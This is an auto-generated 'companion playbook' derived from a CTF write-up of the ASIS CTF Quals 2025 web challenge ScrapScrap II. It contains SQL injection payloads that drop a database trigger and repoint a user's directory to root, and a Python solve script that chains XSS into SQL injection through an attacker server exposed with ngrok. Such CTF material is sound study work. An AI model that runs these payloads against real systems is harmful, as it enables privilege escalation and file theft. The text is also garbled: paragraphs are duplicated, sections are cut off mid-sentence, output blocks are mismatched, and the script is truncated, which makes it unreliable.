# ScrapScrap II

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB2D0E814F37E05D`
> Repository: siunam321/CTF-Writeups
> Original path: ASIS-CTF-Quals-2025/Web/ScrapScrap-II/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ASIS-CTF-Quals-2025/Web/ScrapScrap-II/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** ASIS CTF Quals 2025
**Difficulty:** 

## Description

7 solves / 334 points Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

7 solves / 334 points Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for ScrapScrap II and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Explore Functionalities
- Source Code Review
- Source Code Review (command 2)
- Source Code Review (command 3)

## Tools

python, strings, file, docker

## Phases

### analysis: Explore Functionalities

Previously, we chained a reflected XSS vulnerability with a SQL injection vulnerability to escalate our role to user. For testing user role related functionailities, we can login as user superbot. The credentials can be seen in docker-compose.yml: Upon logging in, we can see there are 2 new features, "Scrap a website" and "My Scraps": In "Scrap a website" (Endpoint /scrap), we can enter a website to scrap. Let's try https://webscraper.io/test-sites/e-commerce/allinone, a playground for web scrap

**Expected:** [...]
    environment:
      [...]
      - BOT_USERNAME=superbot
      - BOT_PWD=87bb2d5daf6721618a3bd599158a1f6a

### exploitation: Source Code Review

The source code of this challenge is the same as the previous one. You can download it from here. First off, where's the flag? What's the objective in this challenge? In challenge/Dockerfile, we can see that the flag file is copied to /flag.txt: Therefore, our goal is to somehow leak the flag file and read. Or, gain RCE (Remote Code Execution). Since we suspect there's a potential arbitrary file read vulnerability in the "My Scraps" page, let's read that router's logic! In challenge/src/routes/f

```javascript
router.get('/', requireAuth, (req, res) => {
  let entries = listDirectory(req.session.user.scrap_dir);
  res.render('files', { entries });
});
```

**Expected:** RUN apt-get update && apt-get install -y \
      google-chrome-stable uuid \
      [...]
[...]
COPY ./flag.txt /
RUN mv /flag.txt /flag`uuid`.txt
...
const fs = require('fs');
const path = require('path');
[...]
function listDirectory(directory, scrapname = "") {
  let entries = [];
  try {
    if (fs.existsSync(directory)) {
      entries = fs.readdirSync(directory).map(name => ({
        name,
        path: scrapname == "" ? path.join(directory, name).split("/").pop() : scrapname+"/"+path.join(directory, name).split("/").pop()
      }));
    }
  } catch {}
  return entries;
}
...
router.post('/login', async (req, res) => {
  [...]
  const user = await findUserByUsername(username);
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
...
router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length <= 50
      && typeof req.body.log === 'string') {
        datab

### exploitation: Source Code Review (command 2)

The source code of this challenge is the same as the previous one. You can download it from here. First off, where's the flag? What's the objective in this challenge? In challenge/Dockerfile, we can see that the flag file is copied to /flag.txt: Therefore, our goal is to somehow leak the flag file and read. Or, gain RCE (Remote Code Execution). Since we suspect there's a potential arbitrary file read vulnerability in the "My Scraps" page, let's read that router's logic! In challenge/src/routes/f

```javascript
router.get('/', requireAuth, (req, res) => {
  let entries = listDirectory(req.session.user.scrap_dir);
  res.render('files', { entries });
});
```

**Expected:** RUN apt-get update && apt-get install -y \
      google-chrome-stable uuid \
      [...]
[...]
COPY ./flag.txt /
RUN mv /flag.txt /flag`uuid`.txt
...
const fs = require('fs');
const path = require('path');
[...]
function listDirectory(directory, scrapname = "") {
  let entries = [];
  try {
    if (fs.existsSync(directory)) {
      entries = fs.readdirSync(directory).map(name => ({
        name,
        path: scrapname == "" ? path.join(directory, name).split("/").pop() : scrapname+"/"+path.join(directory, name).split("/").pop()
      }));
    }
  } catch {}
  return entries;
}
...
router.post('/login', async (req, res) => {
  [...]
  const user = await findUserByUsername(username);
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
...
router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length <= 50
      && typeof req.body.log === 'string') {
        datab

### exploitation: Source Code Review (command 3)

The source code of this challenge is the same as the previous one. You can download it from here. First off, where's the flag? What's the objective in this challenge? In challenge/Dockerfile, we can see that the flag file is copied to /flag.txt: Therefore, our goal is to somehow leak the flag file and read. Or, gain RCE (Remote Code Execution). Since we suspect there's a potential arbitrary file read vulnerability in the "My Scraps" page, let's read that router's logic! In challenge/src/routes/f

Documented artifact:
CREATE TABLE IF NOT EXISTS users (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  username TEXT NOT NULL UNIQUE,
  password TEXT NOT NULL,
  data_dir TEXT NOT NULL UNIQUE CHECK(length(data_dir)=8),
  scrap_dir TEXT NOT NULL UNIQUE,
  role TEXT NOT NULL DEFAULT 'demo'
);

**Expected:** RUN apt-get update && apt-get install -y \
      google-chrome-stable uuid \
      [...]
[...]
COPY ./flag.txt /
RUN mv /flag.txt /flag`uuid`.txt
...
const fs = require('fs');
const path = require('path');
[...]
function listDirectory(directory, scrapname = "") {
  let entries = [];
  try {
    if (fs.existsSync(directory)) {
      entries = fs.readdirSync(directory).map(name => ({
        name,
        path: scrapname == "" ? path.join(directory, name).split("/").pop() : scrapname+"/"+path.join(directory, name).split("/").pop()
      }));
    }
  } catch {}
  return entries;
}
...
router.post('/login', async (req, res) => {
  [...]
  const user = await findUserByUsername(username);
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
...
router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length <= 50
      && typeof req.body.log === 'string') {
        datab

### analysis: Ahh What The `TRIGGER`?!

But before we do that, we have to overcome one roadblock. In function initDb, there's a CREATE TRIGGER clause: In SQL, there's a concept called "Trigger". It's similar to "Validation". Before executing a certain operation (I.e.: DELETE, INSERT, UPDATE in SQLite), and if there's a trigger defined in the database, it'll first execute the TRIGGER clause. In the above trigger, users_immutable_dirs, it'll be executed before an UPDATE operation is executed. In this trigger, it'll check whether if the

Documented artifact:
CREATE TRIGGER IF NOT EXISTS users_immutable_dirs
BEFORE UPDATE ON users
FOR EACH ROW
WHEN NEW.data_dir IS NOT OLD.data_dir OR NEW.scrap_dir IS NOT OLD.scrap_dir
BEGIN
  SELECT RAISE(ABORT, 'data_dir and scrap_dir are immutable');
END;

### analysis: Ahh What The `TRIGGER`?! (command 2)

But before we do that, we have to overcome one roadblock. In function initDb, there's a CREATE TRIGGER clause: In SQL, there's a concept called "Trigger". It's similar to "Validation". Before executing a certain operation (I.e.: DELETE, INSERT, UPDATE in SQLite), and if there's a trigger defined in the database, it'll first execute the TRIGGER clause. In the above trigger, users_immutable_dirs, it'll be executed before an UPDATE operation is executed. In this trigger, it'll check whether if the

Documented artifact:
DROP TRIGGER users_immutable_dirs;

### analysis: Ahh What The `TRIGGER`?! (command 3)

But before we do that, we have to overcome one roadblock. In function initDb, there's a CREATE TRIGGER clause: In SQL, there's a concept called "Trigger". It's similar to "Validation". Before executing a certain operation (I.e.: DELETE, INSERT, UPDATE in SQLite), and if there's a trigger defined in the database, it'll first execute the TRIGGER clause. In the above trigger, users_immutable_dirs, it'll be executed before an UPDATE operation is executed. In this trigger, it'll check whether if the

Documented artifact:
');DROP TRIGGER users_immutable_dirs;SELECT

### exploitation: SQL Injection Time!

With that out of the way, let's figure out how to bypass the / character filter! Since we want to read files in the root directory (/), maybe we can traversal the path to /? Of course, this doesn't work at all. First off, it still contains character /. Second off, we might get pass the character length limit. Remember, our payload's maximum length is 50. Hmm... Are there any functions in SQLite that convert, let's say an integer, to an ASCII character? After searching through SQLite's documentat

Documented artifact:
SELECT unhex('41');

**Expected:** Napi::Value Database::Exec(const Napi::CallbackInfo& info) {
    [...]
    Baton* baton = new ExecBaton(db, callback, sql.c_str());
    [...]
}

### exploitation: SQL Injection Time! (command 2)

With that out of the way, let's figure out how to bypass the / character filter! Since we want to read files in the root directory (/), maybe we can traversal the path to /? Of course, this doesn't work at all. First off, it still contains character /. Second off, we might get pass the character length limit. Remember, our payload's maximum length is 50. Hmm... Are there any functions in SQLite that convert, let's say an integer, to an ASCII character? After searching through SQLite's documentat

Documented artifact:
SELECT char(65);

**Expected:** Napi::Value Database::Exec(const Napi::CallbackInfo& info) {
    [...]
    Baton* baton = new ExecBaton(db, callback, sql.c_str());
    [...]
}

### exploitation: SQL Injection Time! (command 3)

With that out of the way, let's figure out how to bypass the / character filter! Since we want to read files in the root directory (/), maybe we can traversal the path to /? Of course, this doesn't work at all. First off, it still contains character /. Second off, we might get pass the character length limit. Remember, our payload's maximum length is 50. Hmm... Are there any functions in SQLite that convert, let's say an integer, to an ASCII character? After searching through SQLite's documentat

Documented artifact:
');UPDATE users SET scrap_dir=char(47) WHERE id=1;SELECT

**Expected:** Napi::Value Database::Exec(const Napi::CallbackInfo& info) {
    [...]
    Baton* baton = new ExecBaton(db, callback, sql.c_str());
    [...]
}

### exploitation: Exploitation

Armed with above information, we can get the final flag by: 1. Drop trigger users_immutable_dirs via SQL injection 2. Update our user scrap_dir column value to / via SQL injection 3. Login to our user again and get the flag filename in /files 4. Read the flag file in /files/flag.txt To automate the above steps, I've written the following Python solve script: (Including previous challenge steps) solve.py Setup port forwarding via ngrok

```python
from string import ascii_letters
from flask import Flask
from time import sleep
from threading import Thread
import requests
import random
import urllib.parse
import re

ATTACKER_SLEEP_ENDPOINT = '/sleep'
SLEEP_TIME_SECOND = 10
app = Flask(__name__)

@app.route(ATTACKER_SLEEP_ENDPOINT)
def sleepPls():
    sleep(SLEEP_TIME_SECOND)
    return ''
    
class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.username = self.password = <REDACTED_SECRET>
        self.session = requests.session()
        self.REGISTER_ENDPOINT = '/register'
        self.LOGIN_ENDPOINT = '/login'
        self.SHOW_USER_DETAILS_ENDPOINT = '/me'
        self.CHECKER_ENDPOINT = '/checker'
        self.BOT_REPORTING_ENDPOINT = '/checker/visit'
        self.LOGOUT_ENDPOINT = '/logout'
        self.SCRAP_ENDPOINT = '/scrap'
        self.FILES_ENDPOINT = '/files'
        self.SQL_INJECTION_ENDPOINT = '/debug/create_log'
        self.APP_URL = 'http://localhost:3000'
        self.FLAG_REGEX = re.compile(r'(<REDACTED_FLAG>')
        self.FLAG_FILENAME_REGEX = re.compile(r'/(flag.*\.txt)')

    @staticmethod
    def generateRandomString(length):
        return ''.join(random.choice(ascii_letters) for _ in range(length))

    @staticmethod
    def hexlify(string, prefix='\\x'):
        return ''.join([f'{prefix}{byte:02x}' for byte in string.encode()])

    def register(self):
        print(f'[*] Registering new user {self.username} with password "{self.password}"...')
        data = {
            'username': self.username,
            'password': self.password
        }
        self.session.post(f'{self.baseUrl}{self.REGISTER_ENDPOINT}', data=data, allow_redirects=False)

    def login(self):
        print(f'[*] Logging in as user {self.username}...')
        data = {
            'username': self.username,
            'password': self.password
        }
        self.session.post(f'{self.baseUrl}{self.LOGIN_ENDPOINT}', data=data, allow_redirects=False)

    def getOurUserDetails(self):
        return self.session.get(f'{self.baseUrl}{self.SHOW_USER_DETAILS_ENDPOINT}').json()

    def constructBotVisitUrl(self, userId, attackerDomain):
        sqlInjectionPayload = f'\');UPDATE users SET role="user" WHERE id={userId}\x00'
        if (sqlInjectionPayloadLength := len(sqlInjectionPayload)) > 50:
            print(f'[*] Our SQL injection payload is too long: {sqlInjectionPayloadLength}')
            exit()

        javaScriptPayload = f'fetch(\'/debug/create_log\', {{ method: \'POST\', body: new URLSearchParams({{ \'log\': \'{Solver.hexlify(sqlInjectionPayload)}\' }})}})'
        xssPayload = urllib.parse.quote(f'img src onerror="eval({javaScriptPayload})">')

        botAppUrl = f'{self.APP_URL}{self.CHECKER_ENDPOINT}'
        attackerUrl = f'http://{attackerDomain}{ATTACKER_SLEEP_ENDPOINT}{urllib.parse.quote("?payload=")}{xssPayload}'
        visitUrl = f'{botAppUrl}?url={attackerUrl}'
        return visitUrl

    def startWebServer(self):
        print('[*] Starting our web server...')
        thread = Thread(target=app.run, args=('0.0.0.0',))
        thread.start()

    def reportToBot(self, url):
        print(f'[*] Visiting URL for bot: {url}')
        data = { 'url': url }
        self.session.post(f'{self.baseUrl}{self.BOT_REPORTING_ENDPOINT}', data=data, proxies={ 'http': 'http://localhost:8080' })

    def logout(self):
        print(f'[*] Logging out as user {self.username}...')
        self.session.post(f'{self.baseUrl}{self.LOGOUT_ENDPOINT}')

    def getFlag1(self):
        responseText = self.session.get(f'{self.baseUrl}{self.SCRAP_ENDPOINT}').text
        if (flagMatch := self.FLAG_REGEX.search(responseText)) is None:
            print(f'[-] Unable to find the flag. Response text:\n{responseText}')
            exit()

        return flagMatch.group(1)

    def escalateToUserRole(self, attackerDomain):
        self.register()
        self.login()

        user = self.getOurUserDetails()
        print(f'[*] User ID: {user["id"]} | Role: {user["role"]}')
        botUrl = self.constructBotVisitUrl(user['id'], attackerDomain)

        self.startWebServer()
        self.reportToBot(botUrl)

        self.logout()
        self.login()
        user = self.getOurUserDetails()
        print(f'[*] User ID: {user["id"]} | Role: {user["role"]}')
        if user['role'] != 'user':
            print('[-] Our user doesn\'t have role "user"')
            exit()

        flag1 = self.getFlag1()
        print(f'[+] Flag 1: {flag1}')
        return user['id']

    def sqlInjection(self, payload):
        data = { 'log': payload }
        self.session.post(f'{self.baseUrl}{self.SQL_INJECTION_ENDPOINT}', data=data)

    def getFlagFilename(self):
        responseText = self.session.get(f'{self.baseUrl}{self.FILES_ENDPOINT}').text
        if (flagFilenameMatch := self.FLAG_FILENAME_REGEX.search(responseText)) is None:
            print(f'[-] Unable to get the flag filename. Response text:\n{responseText}
```

**Expected:** ┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-II]-[2025/09/09|21:54:41(HKT)]
└> ngrok tcp 5000
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:19141 -> localhost:5000                             
[...]
...
┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-II]-[2025/09/09|21:54:45(HKT)]
└> python3 solve.py
[*] Registering new user RPnlKfanxh with password "RPnlKfanxh"...
[*] Logging in as user RPnlKfanxh...
[*] User ID: 2 | Role: demo
[*] Starting our web server...
[*] Visiting URL for bot: http://localhost:3000/checker?url=http://0.tcp.ap.ngrok.io:19141/sleep%3Fpayload%3D%3C%3Ci%3Eimg%20src%20onerror%3D%22eval%28fetch%28%27/debug/create_log%27%2C%20%7B%20method%3A%20%27POST%27%2C%20body%3A%20new%20URLSearchParams%28%7B%20%27log%27%3A%20%27%5Cx27%5Cx29%5Cx3b%5Cx55%5Cx50%5Cx44%5Cx41%5Cx54%5Cx45%5Cx20%5Cx75%5Cx73%5Cx65%5Cx72%5Cx73%5Cx20%5Cx53%5Cx45%5Cx54%5Cx20%5Cx72%5Cx6f%5Cx6c%5Cx65%5Cx3d%5Cx22%5Cx75%5Cx73%5Cx65%5Cx72%5Cx22%5Cx20%5Cx57%5Cx48%5Cx45%5Cx52%5Cx45%5Cx20%5Cx69%5Cx64%5Cx3d%5Cx32%5Cx3b%5Cx53%5Cx45%5Cx4c%5Cx45%5Cx43%5Cx54%27%20%7D%29%7D%29%29%22%3C/i%3E%3E
[...]
[*] Logging out as user RPnlKfanxh...
[*] Logging in as user RPnlKfanxh...
[*] User ID: 2 | Role: u

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `ASIS-CTF-Quals-2025/Web/ScrapScrap-II/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ASIS-CTF-Quals-2025/Web/ScrapScrap-II/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
